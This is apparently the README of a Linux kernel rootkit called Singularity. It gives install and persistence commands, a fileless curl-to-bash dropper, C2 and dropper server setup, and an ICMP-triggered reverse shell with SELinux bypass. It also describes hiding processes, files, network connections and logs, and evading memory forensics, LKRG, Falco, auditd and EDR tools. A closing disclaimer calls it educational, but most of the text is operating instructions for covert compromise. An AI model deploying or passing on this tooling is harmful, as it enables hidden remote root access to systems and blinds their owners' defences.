# Singularity - Stealthy Linux Kernel Rootkit

<img src="https://i.imgur.com/n3U5fsP.jpeg" alt="Singularity Rootkit" width="600"/>

> *"Shall we give forensics a little work?"*

**Singularity** is a powerful Linux Kernel Module (LKM) rootkit with broad cross-kernel support (3.10 through 6.12; 6.8 is the last fully validated cell). It provides comprehensive stealth capabilities through advanced system call hooking via ftrace (≥4.17) or kprobe (pre-4.17) infrastructure, selected at build time from TARGET_KVER.

**Full Research Article (outdated version)**: [Singularity: A Final Boss Linux Kernel Rootkit](https://blog.kyntra.io/Singularity-A-final-boss-linux-kernel-rootkit)

**EDR Evasion Case Study**: [Bypassing Elastic EDR with Singularity](https://matheuzsecurity.github.io/hacking/bypassing-elastic/)

**POC Video: Singularity vs eBPF security tools**: [Singularity vs eBPF security tools](https://www.youtube.com/watch?v=ByEp137w3Ks)

**Breaking eBPF Security with Singularity hooks**: [Breaking eBPF](https://matheuzsecurity.github.io/hacking/ebpf-security-tools-hacking/)

**Singularity Rootkit: Evading Elastic Defend Module Load Detection** [Bypassing Elastic Defend](https://matheuzsecurity.github.io/hacking/elastic-trusted-pid-bypass/)

## What is Singularity?

Singularity is a sophisticated rootkit that operates at the kernel level, providing:

- **Process Hiding**: Make any process completely invisible to the system
- **File & Directory Hiding**: Conceal files using pattern matching
- **Network Stealth**: Hide TCP/UDP connections, ports, and conntrack entries
- **Log Sanitization**: Filter kernel logs and system journals in real-time
- **Self-Hiding**: Remove itself from module lists and system monitoring
- **Remote Access**: ChaCha20-encrypted ICMP-triggered reverse shell with automatic hiding
- **Anti-Detection**: Evade eBPF-based runtime security tools (Falco, Tracee), bypass Linux Kernel Runtime Guard (LKRG), and prevent io_uring bypass attempts
- **Audit Evasion**: Drop audit messages for hidden processes at netlink level with statistics tracking and socket inode filtering
- **Memory Forensics Evasion**: Block LiME and AVML acquisition paths and filter /proc/kcore, /proc/kallsyms, /proc/vmallocinfo on all tiers — LiME page copies are zeroed for module pages and hidden task_struct ranges (`copy_mc_to_kernel`/`copy_page` kretprobes with a per-call pool for partial ranges, plus write-sink redaction for kmap-based dumpers on `kernel_write`/`vfs_write`/`kernel_sendmsg`, including cross-page chunks up to 32 KiB), /dev/mem System RAM reads are blocked by CONFIG_STRICT_DEVMEM, and /dev/crash is absent or returns 0 bytes; a raw physical-RAM dump through an uninstrumented kernel module still contains module text/rodata and hidden task_structs (structural residual)
- **Cgroup Filtering**: Filter hidden PIDs from cgroup.procs
- **Syslog Evasion**: Hook do_syslog to filter klogctl() kernel ring buffer access
- **Debugfs Evasion**: Filter output of tools like debugfs that read raw block devices
- **Conntrack Filtering**: Hide connections from /proc/net/nf_conntrack and netlink SOCK_DIAG/NETFILTER queries
- **SELinux Evasion**: Automatic SELinux enforcing mode bypass on ICMP trigger
- **LKRG Bypass**: Evade Linux Kernel Runtime Guard detection mechanisms
- **eBPF Security Bypass**: Hide processes from eBPF-based runtime security tools (Falco, Tracee)
- **Cross-Kernel Support**: Runs on kernels 3.10 through 6.12 — CentOS 7, Ubuntu 16.04/20.04/24.04, Debian 12/13; all 8 cells green in full-suite 52648987811 (8/8; LKRG 52648987849 8/8; `test/matrix/RESULTS.md`, `TODO.md`)
- **Automatic Hook Backend**: ftrace on kernels ≥4.17, kprobe-based fallback on older kernels — no manual selection required
- **Persistence**: Survives reboots via initrd (Ubuntu/Debian), dracut (CentOS/RHEL), or systemd service (kernel 4.4). On >=4.17 the initrd stager loads a small stage-1 seed LKM; its init synchronously chainloads the real module from anonymous shmem via the kernel's static loader (`init_module_from_file`, fallback `load_module`; 3 retries, and a failed load fails the seed insmod instead of reporting false success), suppresses the `module_load` tracepoint for stage-2, and stage-2 adopts/hides the seed from sysfs/modules/kallsyms/BTF/dmesg/kmsg and its remove uevent.

## Features

- Process-subtree hiding for operator-spawned tools (the v8.9 `kill -59` trigger was removed; sending -59 now terminates the caller)
- Pattern-based filesystem hiding for files and directories
- Network connection concealment from netstat, ss, conntrack, and packet analyzers
- Advanced netlink filtering (SOCK_DIAG, NETFILTER/conntrack messages)
- Real-time kernel log filtering for dmesg, journalctl, and klogctl
- Module self-hiding from lsmod and /sys/module
- Automatic kernel taint flag normalization
- BPF data filtering to prevent eBPF-based detection
- io_uring protection against asynchronous I/O bypass
- Log masking for kernel messages and system logs
- Evasion of standard rootkit detectors (unhide, chkrootkit, rkhunter)
- Automatic child process tracking and hiding via tracepoint hooks
- Multi-architecture support (x64 + ia32)
- Network packet-level filtering with raw socket protection
- Protection against all file I/O variants (read, write, splice, sendfile, tee, copy_file_range)
- Netlink-level audit message filtering with statistics tracking to evade auditd detection
- Socket inode tracking for comprehensive network hiding
- Cgroup PID filtering to prevent detection via `/sys/fs/cgroup/*/cgroup.procs`
- TaskStats netlink blocking to prevent PID enumeration
- Physical memory acquisition resistance (all tiers): kretprobes on `copy_mc_to_kernel` (>= 5.8) and `copy_page` (< 5.8) intercept LiME page copies and redirect full module pages to the zero page and registered hidden-task partial ranges to a per-call pool page (slot released on function return); kretprobes on `kernel_write`, `vfs_write` (< 5.10, KERNEL_DS only) and `kernel_sendmsg` redact direct-map page buffers of kmap-based dumpers (LiME 1.7.5); dynamic ftrace trampolines are registered as full module pages; AVML is blocked via /proc/kcore read denial, CONFIG_STRICT_DEVMEM (/dev/mem) and /dev/crash absence (AVML has no kernel-module/ioremap acquisition path)
- /proc/kcore, /proc/kallsyms, /proc/vmallocinfo read filtering
- do_syslog hook to filter klogctl() and prevent kernel ring buffer leaks
- Block device output filtering to evade debugfs and similar disk forensics tools
- journalctl -k output filtering via write hook
- SELinux enforcing mode bypass capability for ICMP-triggered shells
- LKRG integrity checks bypass for hidden processes
- Falco event hiding via BPF ringbuffer and perf event interception
- Cross-kernel compatibility: 3.10 (CentOS 7) through 6.12; all 8 cells green in full-suite 52648987811 (LKRG 52648987849 8/8; see `test/matrix/RESULTS.md`, `TODO.md`)
- Automatic hook backend selection: ftrace (≥4.17) or kprobe (<4.17) chosen at load time
- Persistence across reboots: initrd/initramfs-tools (Ubuntu/Debian), dracut (CentOS 7), systemd kmod-net-mgr.service (kernel 4.4)
- ChaCha20-encrypted ICMP reverse shell payload with stager supporting init_module and finit_module(memfd)
- BPF ring-buffer telemetry filtering to suppress hidden-process events in Falco, Tracee, and bpftool

## Kernel Compatibility

| Kernel | Distribution | Hook Backend | Persistence |
|--------|-------------|--------------|-------------|
| 3.10 | CentOS 7 | kprobe | dracut (`usr/lib/dracut`) |
| 4.4 | Ubuntu 16.04 | kprobe | systemd (`kmod-net-mgr.service`, After=sshd) |
| 5.4 | Ubuntu 20.04 | ftrace | initrd (initramfs-tools) |
| 6.1 | Debian 12 | ftrace | initrd (initramfs-tools) |
| 6.8 | Ubuntu 24.04 | ftrace | initrd (initramfs-tools) |
| 6.12 | Debian 13 (Trixie) | ftrace | initrd (initramfs-tools); validated in 8-cell matrix 52648987811 |

Hook backend is selected automatically at load time by `hook_helper.h` — no manual configuration needed.

## Installation

### Prerequisites

- Linux kernel 3.10 through 6.12 (all 8 cells 3.10, 4.4, 5.4, 5.10, 5.15, 6.1, 6.8, 6.12 green in full-suite 52648987811 (8/8); LKRG 52648987849 8/8; see `test/matrix/RESULTS.md`)
- Kernel headers for your running kernel
- GCC and Make
- Root access

### Quick Install
```bash
cd /dev/shm
# This fork carries the v9.x changes; upstream MatheuZSecurity/Singularity
# predates them and its setup.sh lacks the release gate.
git clone https://github.com/tabitob/Singularity.git Singularity
cd Singularity
# required: non-default C2 endpoint and a 32-byte TRIGGER_SECRET — the
# release precheck refuses the shipped dev defaults (config.mk.example)
cp config.mk.example config.mk
$EDITOR config.mk
sudo bash setup.sh
cd ..
```

### Persistence (survive reboots)
`setup.sh` only loads the module (insmod). To install reboot persistence run
`sudo bash persist/install.sh dist` (initramfs-tools path A; the script picks
up `TRIGGER_SECRET` from `config.mk`); OPERATOR.md documents
the dracut (CentOS 7) and systemd (kernel 4.4) variants. Removal:
`TRIGGER_SECRET=... sudo -E bash persist/uninstall.sh` then reboot.

That's it. The module automatically:
- Hides itself from lsmod, /proc/modules, /sys/module
- Clears kernel taint flags
- Filters sensitive strings from dmesg, journalctl -k, klogctl
- Starts protecting your hidden files and processes

### Important Notes

**The module automatically hides itself after loading**

**There is no in-kernel unload; `persist/uninstall.sh` removes the module and its persistence (see OPERATOR.md)**

**Test in a VM first - cannot be removed without restarting**

## Server Setup (Dropper + Compile Service)

The fileless one-liner (`curl .../drop.sh/<token> | bash`) needs two Python
services running from the repository root: the compile service on port `8099`
and the dropper/C2 server on port `8453`.

### Compile service

Required environment:

| Variable | Purpose |
|----------|---------|
| `CS_TOKEN` | Client `X-Token` shared secret |
| `CS_CI_TOKEN` | GitHub Actions callback token |
| `GH_REPO` | `tabitob/Singularity` |
| `GH_TOKEN` | GitHub token with `actions:write/read` and `contents:read` |
| `CS_PUBLIC_URL` | Public compile-service URL passed to the workflow |
| `CS_BIND` / `CS_PORT` | Bind address and port (defaults `0.0.0.0:8099`) |

```bash
CS_TOKEN=<client-token> CS_CI_TOKEN=<ci-token> \
GH_REPO=tabitob/Singularity GH_TOKEN=<github-token> \
CS_PUBLIC_URL=http://<server-ip>:8099 \
python3 server/compile_service.py
```

### Dropper server

```bash
TOKEN=<client-token> CS_URL=http://<server-ip>:8099 \
CS_TOKEN=<client-token> PUBLIC_URL=http://<server-ip>:8453 \
PORT=8453 BIND=0.0.0.0 \
python3 server/dropper_server.py
```

### Background start (this lab host)

The lab keeps secrets outside the repository in
`/home/user/maldev/.singularity-compile.env` and
`/home/user/maldev/.singularity-dropper.env`:

```bash
cd /home/user/maldev/singularity

nohup bash -c 'set -a; . /home/user/maldev/.singularity-compile.env; set +a; \
  exec python3 server/compile_service.py' \
  >/tmp/singularity-compile.log 2>&1 &

nohup bash -c 'set -a; . /home/user/maldev/.singularity-dropper.env; set +a; \
  exec python3 server/dropper_server.py' \
  >/tmp/singularity-dropper.log 2>&1 &
```

Verify both listeners and the dropper response:

```bash
ss -ltnp | grep -E ':(8099|8453)\b'
TOKEN=$(cat /home/user/maldev/.singularity-client-token)
curl -sS -H "X-Token: $TOKEN" http://127.0.0.1:8099/info
curl -sS "http://127.0.0.1:8453/drop.sh/$TOKEN" | head -5
```

Logs: `/tmp/singularity-compile.log` and `/tmp/singularity-dropper.log`.
Stop with `pkill -f 'server/compile_service.py'` and
`pkill -f 'server/dropper_server.py'`.

## Configuration

### Build Configuration via `config.mk`

All settings live in `config.mk` — no need to edit individual C headers. Copy the example and fill in your values before building:

```bash
nano config.mk   # edit in-place, or: cp config.mk.example config.mk
```

| Variable | Default | Description |
|----------|---------|-------------|
| `C2_IP` | *(required)* | C2 server IP address the reverse shell connects back to |
| `C2_PORT` | `8443` | C2 listener port (also auto-applied to network hiding) |
| `TRIGGER_SECRET` | *(required)* | Secret embedded in the ICMP trigger payload |
| `MODULE_NAME` | `net_core_helper` | Name the module registers under (affects hiding patterns) |

The build system propagates all values automatically. `C2_PORT` is used consistently across the ICMP shell, TCP/UDP hiding, and the BPF hook — no need to keep multiple files in sync.


## Usage

### Hide Processes (v9)
The v8.9 `kill -59` / `become_root` process-hiding trigger no longer exists:
signal 59 is not intercepted, so `kill -59 <pid>` terminates the process
instead of hiding it, and no manual one-liner is shipped. The remaining
mechanism is the ICMP/C2 loader path (`modules/icmp.c`), whose shell and
children are hidden by `hide_process_tree`.

<p align="center">
<img src="https://i.imgur.com/wX2g459.png">
</p>

### Hide Files & Directories

Files matching your configured patterns are automatically hidden:
```bash
mkdir singularity
echo "secret" > singularity/data.txt

# Invisible to ls, find, locate
ls -la | grep singularity
# (no output)

# But you can still access it
cat singularity/data.txt
# secret

# cd is blocked for security
cd singularity
# bash: cd: singularity: No such file or directory
```

<p align="center">
<img src="https://i.imgur.com/a8eb6KS.png">
</p>

### Hide Network Connections

Connections on your configured port (default: `C2_PORT=8443`) are automatically hidden:
```bash
# The relay peer must speak the ChaCha20-framed protocol (a plain `nc`
# listener cannot complete the handshake; it is only fine for a hiding demo).
export TRIGGER_SECRET="$(awk '$1=="TRIGGER_SECRET"{print $3}' config.mk)"
python3 dist/c2_session.py --listen 8443 --secret "$TRIGGER_SECRET"

# Invisible to all monitoring
ss -tulpn | grep 8443        # (no output)
netstat -tulpn | grep 8443   # (no output)
lsof -i :8443                # (no output)
cat /proc/net/nf_conntrack | grep 8443  # (no output)

# Even advanced netlink queries are filtered
ss -tapen | grep 8443        # (no output)
conntrack -L | grep 8443     # (no output)
```

Packets are dropped at raw socket level (tpacket_rcv) and hidden from:
- /proc/net/* interfaces (tcp, tcp6, udp, udp6)
- /proc/net/nf_conntrack
- Netlink SOCK_DIAG queries (used by ss, lsof)
- Netlink NETFILTER/conntrack messages (used by conntrack tool)

<p align="center">
<img src="https://i.imgur.com/WUuLu1q.png">
</p>

### ICMP Reverse Shell

Trigger a hidden reverse shell remotely with automatic SELinux bypass:

**1. Start the relay listener (must be the framed peer, not nc):**
```bash
export TRIGGER_SECRET="$(awk '$1=="TRIGGER_SECRET"{print $3}' config.mk)"
python3 dist/c2_session.py --listen "$(awk '$1=="C2_PORT"{print $3}' config.mk)"
```
A plain `nc -lvnp 8443` cannot complete the handshake: the loader sends a
16-byte nonce, waits for the server nonce, and both sides exchange key
confirmation frames before any command is decrypted. Use the script above.

**2. Send ICMP trigger:**
```bash
sudo -E python3 scripts/trigger.py <target_ip>   # TRIGGER_SECRET must be exported
```

**3. Receive root shell** (automatically hidden with all child processes, SELinux enforcing mode bypassed if active). The session is ChaCha20-framed with a 16-byte HMAC-SHA256 tag per frame and a key-confirmation handshake, so a wrong `TRIGGER_SECRET` aborts before any plaintext reaches the PTY.

<p align="center">
<img src="https://i.imgur.com/4bmbmwY.png">
</p>

## Protection Mechanisms

### Ftrace Control Protection

All attempts to disable ftrace are silently intercepted and blocked:
```bash
echo 0 > /proc/sys/kernel/ftrace_enabled       # Appears successful but does nothing
```

Protected syscalls: write, writev, pwrite64, pwritev, pwritev2, sendfile, sendfile64, splice, vmsplice, tee, copy_file_range, io_uring_enter (with intelligent per-PID caching)

### BPF Syscall Filtering

The bpf_hook.c module implements a sophisticated anti-detection system against eBPF-based security tools. Rather than blocking BPF syscalls entirely (which would be a detection fingerprint), it selectively filters data at the kernel level to make hidden processes and connections invisible to eBPF programs.

**Strategy**: Intercept data collection and reporting functions used by eBPF programs, not the BPF syscall itself. This allows legitimate eBPF tools to run normally while preventing them from seeing hidden resources.

**Protected resources**:
- Hidden processes and their entire process tree (up to 10 parent levels)
- Network connections on configured port (default: 8443) or to configured IP address
- Socket inodes associated with hidden processes

**Interception points**:
- Iterator execution (process/socket enumeration)
- Ringbuffer operations (event submission to userspace)
- BPF map operations (PID lookups and insertions)
- Perf event output (legacy eBPF event delivery)
- Seq file writes (output formatting)
- Program execution (context-based filtering)

This approach defeats eBPF security tools without triggering alerts that would come from blocking BPF operations entirely.

### io_uring Protection

Protection against io_uring bypass in ftrace_enabled and tracing_on attempts with intelligent caching (1 second cache per PID to prevent repeated process scanning and reduce overhead)

### Log Sanitization

Real-time filtering of sensitive strings from all kernel log interfaces:

| Interface | Hook | Status |
|-----------|------|--------|
| `dmesg` | read hook on /proc/kmsg | Filtered |
| `journalctl -k` | write hook (output filtering) | Filtered |
| `klogctl()` / `syslog()` | do_syslog hook | Filtered |
| `/sys/kernel/debug/tracing/*` | read hook | Filtered |
| `/var/log/kern.log`, `syslog`, `auth.log` | read hook | Filtered |
| `/proc/kallsyms`, `/proc/kcore`, `/proc/vmallocinfo` | read hook | Filtered |
| `/proc/net/nf_conntrack` | read hook | Filtered |

Filtered keywords: taint, journal, singularity, Singularity, matheuz, zer0t, kallsyms_lookup_name, obliviate, hook, hooked_, constprop, clear_taint, ftrace_helper, fh_install, fh_remove

**Note**: Audit messages for hidden PIDs are dropped at netlink level with statistics tracking (get_blocked_audit_count, get_total_audit_count)

### Disk Forensics Evasion

Singularity hooks the write syscall to detect and filter output from disk forensics tools:

**How it works:**
1. Detects if process has a block device open (`/dev/sda`, `/dev/nvme0n1`, etc)
2. Detects debugfs-style output patterns (inode listings, filesystem metadata)
3. Sanitizes hidden patterns in-place (replaces with spaces to maintain buffer size/checksums)
```bash
# Hidden files are invisible even to raw disk analysis
debugfs /dev/sda3 -R 'ls -l /path/to/repo'
#            (spaces where "singularity" was)

# The pattern is sanitized in the output buffer
# Checksums remain valid, no corruption
```

**Detected patterns:**
- `debugfs:` prefix
- Inode listings with parentheses
- `Inode count:`, `Block count:`, `Filesystem volume name:`
- `Filesystem UUID:`, `e2fsck`, `Inode:`

### Process Hiding Implementation

Complete hiding from syscalls and kernel interfaces:
- /proc/[pid]/* (openat, readlinkat blocked)
- getdents, getdents64 (directory listing filtered)
- stat, lstat, statx, newfstatat (metadata hidden)
- kill with signal 0 (returns ESRCH)
- getsid, getpgid, getpgrp (returns ESRCH)
- sched_getaffinity, sched_getparam, sched_getscheduler, sched_rr_get_interval (returns ESRCH)
- getpriority (returns ESRCH)
- sysinfo (process count adjusted)
- pidfd_open (returns ESRCH)
- TaskStats netlink queries (returns ESRCH)
- Cgroup PIDs filtered from cgroup.procs

Child processes automatically tracked via `sched_process_fork` tracepoint and `wake_up_new_task` hook. Thread-group members of hidden processes are covered via `pid_is_thread()` across all hiding paths.

### LKRG Bypass

Singularity implements comprehensive evasion against Linux Kernel Runtime Guard:

**Bypassed checks:**
- Process credential validation (p_cmp_creds)
- Task structure integrity (p_cmp_tasks)
- Control Flow Integrity validation (p_ed_pcfi_validate_sp, p_ed_enforce_pcfi)
- Kernel integrity checks (p_check_integrity)
- Exploit detection subsystem (p_exploit_detection_init)
- User-mode helper tracking (p_call_usermodehelper_entry, p_call_usermodehelper_exec_entry)
- Task dumping and enumeration (p_dump_task_f, ed_task_add)
- Kprobe ftrace handler interception

**Features:**
- Automatic LKRG detection and hook installation
- Process lineage verification (hides entire process trees up to 64 levels deep)
- UMH bypass for reverse shell operations
- Module notification system for detecting LKRG loading

Hidden processes are invisible to all LKRG integrity verification mechanisms.

**CI validation:** `lkrg-hosted` runs `test/lkrg_bypass_test.sh` on every hosted
kernel cell (3.10, 4.4, 5.4, 5.10, 5.15, 6.1, 6.8, 6.12) against LKRG 1.0.1
in default enforce mode; run **52648987849** at **6a814af** is green on all
8 cells (red, armed, and late-load `after` legs); prior run **52494587363**
at **412a78e** was also green on all 8 cells.

### Falco Bypass

Singularity implements a comprehensive anti-EDR defense system that prevents eBPF-based security tools from detecting hidden processes and network connections. The protection works by intercepting kernel functions that eBPF programs use to collect and report data.

**Protected against:**
- Falco (event-based runtime security)
- Tracee (security tracing)
- bpftool and ss with BPF backend

**Multi-layer interception:**

1. **Iterator filtering** (bpf_iter_run_prog)
   - Filters sockets on hidden port from TCP/UDP iterators
   - Hides processes and their children from task iterators
   - Prevents detection via `ss` and process enumeration tools

2. **Ringbuffer event blocking** (bpf_ringbuf_output, bpf_ringbuf_reserve, bpf_ringbuf_submit)
   - Detects Falco event structures by analyzing header format
   - Blocks event allocation, submission, and output for hidden PIDs
   - Prevents syscall events from reaching Falco userspace agent

3. **BPF map manipulation** (bpf_map_lookup_elem, bpf_map_update_elem)
   - Returns NULL when eBPF looks up hidden PIDs in maps
   - Silently drops map insertions where key is a hidden PID
   - Prevents eBPF security tools from tracking hidden processes

4. **Perf event suppression** (perf_event_output, perf_trace_run_bpf_submit)
   - Blocks perf-based event submission from hidden processes
   - Prevents legacy eBPF tools from receiving trace data

5. **Seq file filtering** (bpf_seq_write, bpf_seq_printf)
   - Scans output data for hidden PIDs before writing
   - Prevents leakage via /proc interfaces used by eBPF iterators

6. **Program execution control** (__bpf_prog_run)
   - Blocks eBPF program execution when running in hidden process context
   - Prevents any eBPF-based monitoring of hidden process internals

**Socket and connection hiding:**
- Caches hidden IP address for performance
- Filters sockets based on configured port and configured IP
- Hides both IPv4 and IPv6 connections
- Works at iterator level (before data reaches eBPF programs)

**Process lineage tracking:**
- Traces parent process chain up to 10 levels deep
- Automatically hides all descendants of hidden processes
- Ensures child processes spawned after hiding remain invisible

Hidden processes and connections generate zero events visible to eBPF security tools.

## Bypassed Security Tools

**Process Monitoring**: ps, top, htop, atop, pidof

**Filesystem**: ls, find, locate, stat, lstat, readlink, tree

**Disk Forensics**: debugfs, e2fsck (output filtered via write hook)

**Memory Forensics**: LiME (physical pages zeroed on all tiers — kretprobes on `copy_mc_to_kernel` >= 5.8 and `copy_page` < 5.8 redirect full module pages to the zero page and partial hidden-task ranges to a kretprobe-lifetime pool page; `kernel_write`/`vfs_write`/`kernel_sendmsg` redact kmap-based LiME 1.7.5 buffers; armed C22 verifies module-page/partial-page/write-sink redaction, intact controls, and 2x500 concurrent partial copies), AVML (blocked at /proc/kcore read; /dev/mem System RAM denied by CONFIG_STRICT_DEVMEM; /dev/crash absent or 0-byte read; AVML's userland sources are only /dev/crash, /dev/mem, /proc/kcore, raw file — no kernel-module/ioremap path), Volatility `linux.hidden_modules` is not run in hosted CI (needs per-kernel ISF + image and Python 3.8+ on 3.10/4.4 guests); C22 observer's full module-region `__module_text_address` scan covers the same observable, with `mod_tree` removal active on >= 4.4 (3.10 is list-only). An arbitrary kernel module can still read the direct map with its own copy primitive (structural residual)

**Network**: netstat, ss, lsof, tcpdump, wireshark, conntrack, nload, iftop, /proc/net/*

**Logs & Traces**: dmesg, journalctl, klogctl, strace, ltrace, ftrace, perf

**Rootkit Detectors**: unhide, chkrootkit, rkhunter, OSSEC

**Module Detection**: lsmod, modinfo, /sys/module, /proc/modules, kmod

**Kernel Security**: LKRG (Linux Kernel Runtime Guard)

**eBPF Security Tools**:
- Falco (runtime security monitoring)
- Tracee (security tracing)
- bpftrace, bpftool (when used for monitoring)

**EDR/Monitoring**: io_uring-based monitors, some Linux EDR solutions, auditd

## Syscall Hooks

| Syscall/Function | Module | Purpose |
|---------|--------|---------|
| getdents, getdents64 | hiding_directory.c | Filter directory entries, hide PIDs |
| stat, lstat, newstat, newlstat, statx, newfstatat | hiding_stat.c | Hide file metadata, adjust nlink |
| fstat, fstat64 | open.c | Same spoof on the fd path (initrd size/ctime) |
| getpriority | hiding_stat.c | Hide priority queries for hidden PIDs |
| openat | open.c | Block access to hidden /proc/[pid] |
| readlinkat | hiding_readlink.c | Block symlink resolution |
| chdir | hiding_chdir.c | Prevent cd into hidden dirs |
| read, pread64, readv, preadv | clear_taint_dmesg.c | Filter kernel logs, kcore, kallsyms, cgroup PIDs, nf_conntrack |
| do_syslog | clear_taint_dmesg.c | Filter klogctl()/syslog() kernel ring buffer |
| sched_debug_show | clear_taint_dmesg.c | Filter scheduler debug output |
| write, writev, pwrite64, pwritev, pwritev2 | hooks_write.c | Block ftrace control + filter disk forensics + filter journalctl output |
| sendfile, sendfile64, copy_file_range | hooks_write.c | Block file copies to protected files |
| splice, vmsplice, tee | hooks_write.c | Block pipe-based writes to protected files |
| io_uring_enter | hooks_write.c | Block async I/O bypass with PID caching |
| ~~kill, getsid, getpgid, getpgrp, sched_*, sysinfo, pidfd_open~~ | ~~become_root.c~~ | Removed in v8.9 — no signal trigger |
| tcp4_seq_show, tcp6_seq_show | hiding_tcp.c | Hide TCP connections from /proc/net |
| udp4_seq_show, udp6_seq_show | hiding_tcp.c | Hide UDP connections from /proc/net |
| tpacket_rcv | hiding_tcp.c | Drop packets at raw socket level |
| recvmsg, recvfrom | audit.c | Filter netlink SOCK_DIAG and NETFILTER messages |
| netlink_unicast | audit.c | Drop audit messages for hidden PIDs |
| audit_log_start | audit.c | Block audit log creation for hidden processes |
| bpf | bpf_hook.c | Filter eBPF operations for hidden PIDs |
| bpf_iter_run_prog | bpf_hook.c | Hide hidden processes from BPF iterators |
| bpf_seq_write, bpf_seq_printf | bpf_hook.c | Filter BPF seq file output |
| bpf_ringbuf_output, bpf_ringbuf_reserve, bpf_ringbuf_submit | bpf_hook.c | Filter Falco events via ringbuffer |
| bpf_map_lookup_elem, bpf_map_update_elem | bpf_hook.c | Filter BPF map operations |
| perf_event_output, perf_trace_run_bpf_submit | bpf_hook.c | Filter perf events for hidden processes |
| __bpf_prog_run | bpf_hook.c | Filter BPF program execution |
| icmp_rcv | icmp.c | ICMP-triggered reverse shell with SELinux bypass |
| taskstats_user_cmd | task.c | Block TaskStats queries for hidden PIDs |
| sched_process_fork (tracepoint) | trace.c | Track child processes |
| wake_up_new_task | trace.c | Track child processes (fork paths that skip the tracepoint) |
| copy_mc_to_kernel / copy_page (kretprobe) | selfdefense.c | Zero module pages and hidden task_struct partial ranges in LiME physical dumps (>= 5.8 / < 5.8) |
| kernel_write / vfs_write / kernel_sendmsg (kretprobe) | selfdefense.c | Redact module-owned/partial page buffers at write sinks (kmap-based LiME 1.7.5) |
| __inet_hash / inet_unhash / __inet6_hash | hiding_tcp.c | Track hidden IPv4/IPv6 TCP sockets for /proc/net/sockstat{,6} accounting |
| __x64_sys_ioprio_set / __ia32_sys_ioprio_set / sys_ioprio_set | pid_probes.c | Hide hidden PIDs from ioprio_set oracle |
| bpf_ringbuf_reserve_dynptr | bpf_hook.c | Suppress dynptr-based ringbuffer writes from hidden tasks |
| kprobe_ftrace_handler | lkrg_bypass.c | Bypass LKRG kprobe detection |
| p_cmp_creds, p_cmp_tasks | lkrg_bypass.c | Bypass LKRG credential checks |
| p_ed_pcfi_validate_sp, p_ed_enforce_pcfi | lkrg_bypass.c | Bypass LKRG CFI validation |
| p_check_integrity | lkrg_bypass.c | Bypass LKRG integrity checks |
| p_dump_task_f, ed_task_add | lkrg_bypass.c | Hide from LKRG task enumeration |
| p_call_usermodehelper_entry, p_call_usermodehelper_exec_entry | lkrg_bypass.c | Bypass LKRG UMH tracking |
| p_exploit_detection_init | lkrg_bypass.c | Bypass LKRG exploit detection |
| tainted_mask (kthread) | reset_tainted.c | Clear kernel taint flags |
| module_hide_current | hide_module.c | Remove from module lists and sysfs |

**Multi-Architecture Support**: x86_64 (`__x64_sys_*`) and ia32 (`__ia32_sys_*`, `__ia32_compat_sys_*`)

## Tested Kernel Versions

| Kernel Version | Distribution | Status | Notes |
|---------------|--------------|--------|-------|
| 6.8.0-147-generic | Ubuntu 24.04 | Validated (8-cell matrix 52648987811) | battery/regression/e2e/C2 pass |
| 6.12.0-174.el10.x86_64 | CentOS Stream 10 | Not in current 8-cell matrix | RHEL-based kernel |
| 6.12.48+deb13-amd64 | Debian 13 (Trixie) | Validated (8-cell matrix 52648987811) | battery/regression/e2e/C2 pass |
| 6.17.8-300.fc43.x86_64 | Fedora 43 | Not in current 8-cell matrix | SELinux enforcing bypass validated (v8) |
| 6.17.0-8-generic | Ubuntu 25.10 | Not in current 8-cell matrix | Newer generic kernel |
| 6.14.0-37-generic | Ubuntu 24.04 | Not in current 8-cell matrix | LKRG and Falco bypass validated |
| 6.12.25-amd64 | Kali Linux | Not in current 8-cell matrix | Kali 6.12.25-1kali1 |
| 6.19.14+kali-amd64 | Kali Linux | Not in current 8-cell matrix | LiME resistance and AVML block validated |
| 3.10.0-1160.el7.x86_64 | CentOS 7 | Validated (8-cell matrix 52648987811) | kprobe backend; dracut persistence |
| 4.4.0-210-generic | Ubuntu 16.04 LTS | Validated (8-cell matrix 52648987811) | kprobe backend; systemd persistence |
| 5.4.0-204-generic | Ubuntu 20.04 LTS | Validated (8-cell matrix 52648987811) | ftrace backend; initrd persistence |
| 5.10 / 5.15 | lab images | Validated (8-cell matrix 52648987811) | ftrace backend; matrix cells 4/5 |
| 6.1.0-37-amd64 | Debian 12 (Bookworm) | Validated (8-cell matrix 52648987811) | ftrace backend; initrd persistence |

## The Plot

Unfortunately for some...

Even with all these filters, protections, and hooks, there are still ways to detect this rootkit.

But if you're a good forensic analyst, DFIR professional, or malware researcher, I'll let you figure it out on your own.

I won't patch for this, because it will be much more OP ;)

## Credits

**Singularity** was created by **MatheuZSecurity** (Matheus Alves)

- LinkedIn: [mathsalves](https://www.linkedin.com/in/mathsalves/)
- Discord: `kprobe`

**Join Rootkit Researchers**: Discord - [https://discord.gg/66N5ZQppU7](https://discord.gg/66N5ZQppU7)

### Code References

- [fuxSocy](https://github.com/iurjscsi1101500/fuxSocy/tree/main)
- [Adrishya](https://github.com/malefax/Adrishya/blob/main/Adrishya.c#L158)
- [MatheuZSecurity/Rootkit](https://github.com/MatheuZSecurity/Rootkit)

### Research Inspiration

- [KoviD](https://github.com/carloslack/KoviD)
- [Basilisk](https://github.com/lil-skelly/basilisk)
- [GOAT Diamorphine rootkit](https://github.com/m0nad/Diamorphine)

## Contributing

- Submit pull requests for improvements
- Report bugs via GitHub issues
- Suggest new evasion techniques
- Share detection methods (for research)

**Found a bug?** Open an issue or contact me on Discord: `kprobe`

**FOR EDUCATIONAL AND RESEARCH PURPOSES ONLY**

Singularity was created as a research project to explore the limits of kernel-level stealth techniques. The goal is to answer one question: **"How far can a rootkit hide if it manages to infiltrate and load into a system?"**

This project exists to:
- Push the boundaries of offensive security research
- Help defenders understand what they're up against
- Provide a learning resource for kernel internals and evasion techniques
- Contribute to the security community's knowledge base

**I am not responsible for any misuse of this software.** If you choose to use Singularity for malicious purposes, that's on you. This tool is provided as-is for research, education, and authorized security testing only.

Test only on systems you own or have explicit written permission to test. Unauthorized access to computer systems is illegal in most jurisdictions.

**Be a researcher, not a criminal.**
